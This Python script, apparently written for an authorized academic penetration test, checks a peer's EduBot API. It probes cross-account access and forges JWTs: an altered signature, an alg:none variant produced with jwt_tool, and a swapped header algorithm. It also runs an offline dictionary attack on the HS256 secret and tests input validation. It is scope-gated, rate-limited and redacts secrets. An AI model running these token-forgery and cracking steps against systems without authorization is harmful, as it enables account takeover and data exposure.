"""Bounded checks on the peer-supplied academic target and two authorized fixtures."""
import argparse
import base64
from datetime import datetime,timezone
import hashlib
import json
import os
from pathlib import Path
import re
import subprocess
import sys
import tempfile
import time
import httpx
import jwt
from dotenv import load_dotenv

ROOT=Path(__file__).resolve().parents[1]
OUT=ROOT/'pentest/evidencias/edubot'
BASE='https://edubot-analytics.onrender.com'
JWT_PATTERN=r'eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*'


def main():
    parser=argparse.ArgumentParser()
    parser.add_argument('--confirm-authorized-fixtures',action='store_true')
    args=parser.parse_args()
    if not args.confirm_authorized_fixtures:
        raise RuntimeError('Requer autorização prévia das responsáveis e contas exclusivas de laboratório.')
    load_dotenv(ROOT/'tmp/edubot/.env',override=False)
    required_variables=['EDUBOT_USER_A','EDUBOT_PASSWORD_A','EDUBOT_USER_B','EDUBOT_PASSWORD_B']
    if not all(os.getenv(key) for key in required_variables):
        raise RuntimeError('Configure as quatro variáveis EDUBOT_* no ambiente privado; não informe senhas por argumento.')
    credentials={alias:{'username':os.environ['EDUBOT_USER_'+alias.upper()],
                       'password':os.environ['EDUBOT_PASSWORD_'+alias.upper()]} for alias in ['a','b']}
    spec=json.loads((ROOT/'tmp/edubot/openapi.json').read_text(encoding='utf-8'))
    required={'/health','/auth/token','/predict','/solicitacoes/{solicitacao_id}'}
    if not required.issubset(spec.get('paths',{})):
        raise RuntimeError('Contrato mudou: revisar escopo antes de executar.')
    OUT.mkdir(parents=True,exist_ok=True)
    records=[]
    created=[]
    tokens=[]
    last=[0.0]
    tool_results={}
    start=datetime.now(timezone.utc).isoformat()

    def sanitize(value):
        text=json.dumps(value,ensure_ascii=False) if not isinstance(value,str) else value
        for account in credentials.values():text=text.replace(account['password'],'[PASSWORD_REDACTED]').replace(account['username'],'[FIXTURE_ACCOUNT]')
        for token in tokens:text=text.replace(token,'[JWT_REDACTED]')
        text=re.sub(JWT_PATTERN,'[JWT_REDACTED]',text)
        return text

    def save():
        for name,value in [('authorized_http.json',records),('jwt_tool_results.json',tool_results)]:
            (OUT/name).write_text(sanitize(value),encoding='utf-8',newline='\n')

    with httpx.Client(base_url=BASE,timeout=httpx.Timeout(65,connect=15),follow_redirects=False,trust_env=False) as http:
        def call(identifier,method,path,*,token=None,body=None,form=None,raw=None,interpretation=''):
            if path not in {'/health','/auth/token','/predict'} and not re.fullmatch(r'/solicitacoes/(?:\d+|invalid)',path):
                raise ValueError('Caminho fora da lista limitada')
            time.sleep(max(0,1.05-(time.monotonic()-last[0])))
            last[0]=time.monotonic()
            headers={'Authorization':'Bearer '+token} if token else {}
            if raw is not None:headers['Content-Type']='application/json'
            payload=body if body is not None else form if form is not None else raw
            began=time.perf_counter()
            response=http.request(method,path,headers=headers,json=body,data=form,content=raw)
            try:data=response.json()
            except ValueError:data={'body_excerpt':response.text[:500]}
            if isinstance(data,dict) and 'access_token' in data:tokens.append(data['access_token'])
            record={'id':identifier,'method':method,'path':path,'request':payload,
                    'authorization':'Bearer presente; redigido' if token else 'ausente',
                    'http_status':response.status_code,'response':data,
                    'elapsed_seconds':round(time.perf_counter()-began,3),
                    'interpretation':interpretation,
                    'headers':{k:response.headers[k] for k in ['content-type','server','strict-transport-security','x-frame-options','x-content-type-options','content-security-policy','retry-after'] if k in response.headers}}
            records.append(record)
            save()
            print(identifier,response.status_code,flush=True)
            if response.status_code==429:raise RuntimeError('Rate limit observado: interrompido, sem repetição automática.')
            return response,data

        try:
            call('EDU-HEALTH','GET','/health')
            access={}
            for alias in ['a','b']:
                response,data=call('EDU-LOGIN-'+alias.upper(),'POST','/auth/token',form=credentials[alias])
                if response.status_code!=200 or 'access_token' not in data:
                    raise RuntimeError('Login de fixture não confirmado; sem novas tentativas de senha.')
                access[alias]=data['access_token']
            token_a=access['a']
            header=jwt.get_unverified_header(token_a)
            claims=jwt.decode(token_a,options={'verify_signature':False})
            tool_results['observed_token']={'alg':header.get('alg'),'claim_names':sorted(claims),
                    'declared_lifetime_seconds':claims.get('exp',0)-claims.get('iat',0),
                    'note':'Leitura de claims não verifica assinatura; token não exportado.'}
            own={}
            for alias in ['a','b']:
                message=f'TP4 TourShield - fixture {alias.upper()} - teste autorizado, sem pedido acadêmico real.'
                response,data=call('EDU-CREATE-'+alias.upper(),'POST','/predict',token=access[alias],body={'mensagem':message})
                if response.status_code!=200 or not isinstance(data.get('id'),int):
                    raise RuntimeError('Criação de fixture não confirmada; interrompido para revisão.')
                own[alias]=data['id'];created.append({'account_alias':alias.upper(),'id':data['id']})
            for alias in ['a','b']:
                call('EDU-OWN-'+alias.upper(),'GET','/solicitacoes/'+str(own[alias]),token=access[alias])
            for actor,owner in [('a','b'),('b','a')]:
                call('EDU-CROSS-'+actor.upper()+'-TO-'+owner.upper(),'GET','/solicitacoes/'+str(own[owner]),token=access[actor],
                     interpretation='Mesmo recurso criado pelas contas autorizadas; 404 indica bloqueio deste acesso, 200 exige análise do corpo.')
            protected='/solicitacoes/'+str(own['a'])
            call('EDU-JWT-ABSENT','GET',protected)
            call('EDU-JWT-MALFORMED','GET',protected,token='invalid-fixture-token')
            parts=token_a.split('.')
            altered=parts[0]+'.'+parts[1]+'.'+('A' if parts[2][0]!='A' else 'B')+parts[2][1:]
            call('EDU-JWT-SIGNATURE','GET',protected,token=altered,
                 interpretation='Assinatura alterada; claims originais preservados.')
            tool=ROOT/'tmp/tp4-tools/jwt_tool.py'
            provenance={'source':'https://raw.githubusercontent.com/ticarpi/jwt_tool/3bc7407cf2222d6a821dcc19c776e5a1b1cb9a9b/jwt_tool.py',
                        'revision':'3bc7407cf2222d6a821dcc19c776e5a1b1cb9a9b',
                        'sha256':'8ca48c1b5b519a583d9eafec37e3933a3c5ffc05b171422bd8ce3b742fbc0e6c',
                        'tool':'jwt_tool 2.3.0','config_isolation':'configuração em diretório temporário, sem alterar código upstream'}
            if not tool.exists():
                download=httpx.get(provenance['source'],timeout=40)
                download.raise_for_status()
                tool.parent.mkdir(parents=True,exist_ok=True)
                tool.write_bytes(download.content)
            assert hashlib.sha256(tool.read_bytes()).hexdigest()==provenance['sha256']
            tool_results['tool_provenance']=provenance
            wordlist=ROOT/'pentest/edubot_wordlist_demo.txt'
            with tempfile.TemporaryDirectory(prefix='edubot-jwt-',dir=ROOT/'tmp') as state:
                def offline(label,flags):
                    command=[sys.executable,'-m','scripts.jwt_tool_isolated','--tool',str(tool),'--state-dir',state,token_a,*flags]
                    if not (Path(state)/'jwtconf.ini').exists():
                        subprocess.run(command,cwd=ROOT,capture_output=True,timeout=90,check=False)
                    began=time.perf_counter()
                    run=subprocess.run(command,cwd=ROOT,capture_output=True,text=True,encoding='utf-8',errors='replace',timeout=90)
                    raw=run.stdout+'\n'+run.stderr
                    elapsed=time.perf_counter()-began
                    cleaned=sanitize(raw).replace(state,'[TEMP_TOOL_STATE]').replace(str(ROOT),'[PROJECT]')
                    if 'CORRECT key' in raw:
                        cleaned='[Saída contendo segredo omitida. jwt_tool indicou correspondência na wordlist; valor não publicado.]'
                    (OUT/f'{label}.txt').write_text(cleaned,encoding='utf-8',newline='\n')
                    info={'exit_code':run.returncode,'elapsed_seconds':round(elapsed,4),'flags':flags,
                          'stdout_file':f'{label}.txt','tool_contacts_target':False}
                    tool_results[label]=info
                    save()
                    return raw,info
                unsigned_output,_=offline('jwt_none_tool',['-X','a'])
                candidates=[]
                for value in re.findall(JWT_PATTERN,unsigned_output):
                    try:
                        if jwt.get_unverified_header(value).get('alg','').lower()=='none':candidates.append(value)
                    except jwt.InvalidTokenError:pass
                if not candidates:raise RuntimeError('jwt_tool não gerou a variante esperada; sem substituição silenciosa.')
                call('EDU-JWT-NONE','GET',protected,token=candidates[0],
                     interpretation='Variante alg:none criada pelo jwt_tool offline e apresentada somente no próprio recurso de teste.')
                cracking,info=offline('jwt_dictionary_tool',['-C','-d',str(wordlist)])
                info['flags']=['-C','-d','pentest/edubot_wordlist_demo.txt']
                info['result']='segredo encontrado; valor omitido' if 'CORRECT key' in cracking else ('não encontrado na lista de seis candidatos' if 'Key not in dictionary' in cracking else 'inconclusivo; conferir saída')
                tool_results['algorithm_confusion']={'status':'não aplicável ao fluxo observado' if header.get('alg')=='HS256' else 'pendente',
                    'reason':'Token observado HS256; não há fluxo RS256/chave pública RSA no contrato recebido. Não foi executado RS256→HS256.'}
                save()
            encoded=base64.urlsafe_b64encode(json.dumps({**header,'alg':'HS384'},separators=(',',':')).encode()).rstrip(b'=').decode()
            call('EDU-JWT-HEADER-ALG','GET',protected,token=encoded+'.'+parts[1]+'.'+parts[2],
                 interpretation='Header alterado sem reassinar: rejeição não isola allowlist de algoritmo da falha de assinatura.')
            for name,payload in [('BLANK',{'mensagem':' '}),('TYPE',{'mensagem':7}),
                                 ('EXTRA',{'mensagem':'Teste TP4 de validação sem efeito acadêmico','owner':'fixture-A'}),
                                 ('LENGTH',{'mensagem':'x'*2001})]:
                call('EDU-INPUT-'+name,'POST','/predict',token=token_a,body=payload)
            call('EDU-ID-ZERO','GET','/solicitacoes/0',token=token_a)
            call('EDU-ID-INVALID','GET','/solicitacoes/invalid',token=token_a)
            call('EDU-JSON-MALFORMED','POST','/predict',token=token_a,raw='{"mensagem":')
        finally:
            save()
            summary={'target':BASE,'start_utc':start,'end_utc':datetime.now(timezone.utc).isoformat(),
                     'requests_recorded':len(records),'created_fixtures':created,'credentials_exported':False,
                     'written_authorization':'Mensagem fornecida por Helena em 23/11/2026, com URL e duas contas para testes acadêmicos.',
                     'excluded':'Outros hosts, infraestrutura Render compartilhada, terceiros, carga, alterações de contas e dados fora das fixtures.',
                     'cleanup':'A API documentada não expõe DELETE; informar os IDs criados às responsáveis para eventual limpeza.'}
            (OUT/'authorized_summary.json').write_text(json.dumps(summary,indent=2,ensure_ascii=False),encoding='utf-8',newline='\n')
    print('Verificações limitadas concluídas; credenciais e tokens omitidos.',flush=True)


if __name__=='__main__':main()
